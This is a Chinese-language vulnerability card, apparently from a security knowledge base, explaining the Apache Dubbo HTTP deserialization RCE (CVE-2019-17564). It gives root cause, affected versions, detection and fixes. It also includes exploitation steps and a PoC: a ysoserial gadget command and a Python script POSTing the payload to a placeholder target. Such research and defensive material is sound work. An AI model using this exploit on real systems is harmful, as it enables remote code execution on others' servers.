---
id: web-java-deser-dubbo-http-httpinvoker-java-serialized-rce
title: Dubbo HTTP 协议 HttpInvokerServiceExporter 反序列化（CVE-2019-17564）：Content-Type 为 x-java-serialized-object 的 body 直接 readObject
type: scenario
domain: web
path: web/java/deserialization
technique: dubbo-http-httpinvokerserviceexporter-deserialization
aliases:
- CVE-2019-17564
- Dubbo HTTP 反序列化
- HttpInvokerServiceExporter
- application/x-java-serialized-object
- Dubbo http 协议 RCE
tags:
- java
- dubbo
- spring
- http-invoker
- deserialization
- rce
- cve
cve:
- CVE-2019-17564
severity: critical
confidence: high
status: verified
affected_versions: Apache Dubbo 2.7.0–2.7.4、2.6.0–2.6.7、所有 2.5.x（原文影响版本列表）
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V842
  verified_at: '2026-11-16T03:29:19+08:00'
  notes: 已对照原文与49张图核对；影响版本与图04一致(2.7.0-2.7.4/2.6.0-2.6.7/2.5.x)；readObject先于instanceof、JSON-RPC补丁位移与图10一致；PoC未执行
---

## 一句话结论

Dubbo 用 HTTP 协议暴露服务时，底层直接复用 Spring 的 `HttpInvokerServiceExporter` 处理请求；它把 POST body 当作 Java 原生序列化数据 `readObject`，之后才做 `instanceof RemoteInvocation` 类型检查。攻击者只需把 ysoserial 生成的 CommonsCollections 等 gadget 以 `Content-Type: application/x-java-serialized-object` POST 到服务接口路径，即可在 provider 端触发反序列化 RCE。

## 原理

- Dubbo 的 `http` 协议由 `org.apache.dubbo.rpc.protocol.http.HttpProtocol` 实现，服务注册在 Servlet 容器（示例 `dubbo:protocol name="http" port="8081" server="tomcat"`），请求由 `DispatcherServlet` 转发给 `HttpProtocol$InternalHandler`。
- `InternalHandler.handle` 调用 Spring `HttpInvokerServiceExporter.handleRequest` → `readRemoteInvocation` → `RemoteInvocationSerializingExporter.doReadRemoteInvocation`：
  ```java
  Object obj = ois.readObject();   // CodebaseAwareObjectInputStream
  if (!(obj instanceof RemoteInvocation)) {
      throw new RemoteException("Deserialized object needs to be assignable to type ...");
  }
  ```
  反序列化在类型检查之前完成，攻击者的 gadget 在 `readObject` 阶段就已执行；`instanceof` 失败只会抛异常，不影响命令执行。
- 触发分支由 `Content-Type: application/x-java-serialized-object` 决定，服务路径就是接口全限定名（如 `/org.apache.dubbo.samples.http.api.DemoService`），无需知道具体方法。
- 为什么成立：Dubbo 本意是复用 Spring remoting 的 HTTP 调用协议，但 Spring 的 HttpInvoker 明文约定 body 为 Java 序列化对象，等于把「任意反序列化入口」暴露在网络上，且没有类白名单。
- 官方后续修复方向是不再使用 `HttpInvokerServiceExporter`，改用 `com.googlecode.jsonrpc4j.JsonRpcServer`/`JsonRpcBasicServer#handle` 以 JSON 传递数据。

## 触发条件

- Apache Dubbo 2.7.0–2.7.4、2.6.0–2.6.7 或 2.5.x（原文影响版本）。
- 服务以 `http` 协议暴露（`dubbo:protocol name="http"`），端口可达。
- 目标 classpath 存在可用的 Java 反序列化 gadget（如 CommonsCollections）；JDK 未对该 gadget 做额外限制。
- 攻击者能直接向该端口发送 HTTP POST。

## 利用步骤

1. 确认目标使用 HTTP 协议暴露 Dubbo 服务（抓包可看到 `Content-Type: application/x-java-serialized-object` 的请求与响应）。
2. 用 ysoserial 生成 gadget：`java -jar ysoserial.jar CommonsCollections6 calc | base64 -w0`。
3. 以服务接口全限定名为路径 POST 序列化字节，Content-Type 设为 `application/x-java-serialized-object`。
4. 服务端返回 HTTP 500（例如 `RemoteException: Deserialized object needs to be assignable to type ...`）时命令往往已经执行，观察弹计算器/回连。

## PoC

```text
java -jar ysoserial.jar CommonsCollections6 calc | base64 -w0
```

```python
import requests, base64
url = "http://target:8081/org.apache.dubbo.samples.http.api.DemoService"
payload = base64.b64decode("<ysoserial 输出>")
headers = {"Content-Type": "application/x-java-serialized-object"}
print(requests.post(url, headers=headers, data=payload).text)
```

## 变体与关联

- 任何直接暴露 Spring `HttpInvokerServiceExporter`/`RemoteInvocationSerializingExporter` 的 HTTP 端点都有相同问题，不限于 Dubbo。
- 同类 Dubbo 反序列化入口：dubbo 原生协议的 Hessian2 参数反序列化（见关联卡）、泛化调用 GenericFilter、序列化 ID 篡改等。
- 关联：[[web-java-deser-hessian-dubbo-provider-argument-deserialization-rce]]（dubbo:// 协议的 Hessian 入口）、[[web-java-deser-rome-equalsbean-tostringbean-templatesimpl]]（常见 Java 反序列化 gadget 组合）。

## 检测与防御

- 检测：HTTP 请求 `Content-Type: application/x-java-serialized-object`、body 以 `rO0AB`（Java 序列化魔数）开头、访问路径为 Dubbo 服务接口名；服务端出现 `RemoteInvocationSerializingExporter.doReadRemoteInvocation` 相关异常栈。
- 修复：升级到不再使用 HttpInvokerServiceExporter 的 Dubbo 版本；如必须使用 HTTP 暴露，改用 JSON-RPC/JSON 序列化并禁用 Java 原生反序列化。
- 加固：不要在不可信网络暴露 Dubbo HTTP 端口；反序列化入口加类白名单（ObjectInputFilter）；限制出站与 JNDI。
